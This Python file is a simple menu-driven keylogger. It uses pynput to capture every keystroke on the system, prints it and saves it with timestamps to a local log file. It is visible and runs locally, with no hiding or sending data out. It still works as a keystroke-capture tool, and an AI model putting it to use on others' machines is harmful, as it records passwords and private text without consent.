import pynput.keyboard
import logging

class KeyLoggerApp:
    def __init__(self):
        # Set up logging to save the keystrokes
        self.log_file = "keylog.txt"
        logging.basicConfig(filename=self.log_file, level=logging.INFO, format='%(asctime)s - %(message)s')

        # Define variables for listener and logging state
        self.listener = None
        self.is_logging = False

    # Function to handle key press
    def on_press(self, key):
        try:
            if key.char is None:  # Special key (e.g., shift, ctrl)
                logging.info(f"Special key {key.name} pressed")
                print(f"Special key {key.name} pressed")
            else:
                logging.info(f"Key {key.char} pressed")  # Log the key press
                print(f"Key {key.char} pressed")
        except AttributeError:
            logging.info(f"Special key {key} pressed")
            print(f"Special key {key} pressed")

    # Function to start the keylogger
    def start_keylogger(self):
        if not self.is_logging:
            self.listener = pynput.keyboard.Listener(on_press=self.on_press)
            self.listener.start()  # Start the listener thread
            print("Keylogger Running...")
            self.is_logging = True

    # Function to stop the keylogger
    def stop_keylogger(self):
        if self.is_logging:
            self.listener.stop()  # Stop the listener thread
            print("Keylogger Stopped.")
            self.is_logging = False

    # Menu-driven CLI interface
    def show_menu(self):
        while True:
            print("\nKeylogger Menu")
            print("1. Start Keylogger")
            print("2. Stop Keylogger")
            print("3. Exit")

            choice = input("Enter your choice: ")

            if choice == '1':
                self.start_keylogger()
            elif choice == '2':
                self.stop_keylogger()
            elif choice == '3':
                if self.is_logging:
                    self.stop_keylogger()
                print("Exiting...")
                break
            else:
                print("Invalid choice, please try again.")

# Main function to run the menu-driven application
if __name__ == "__main__":
    app = KeyLoggerApp()
    app.show_menu()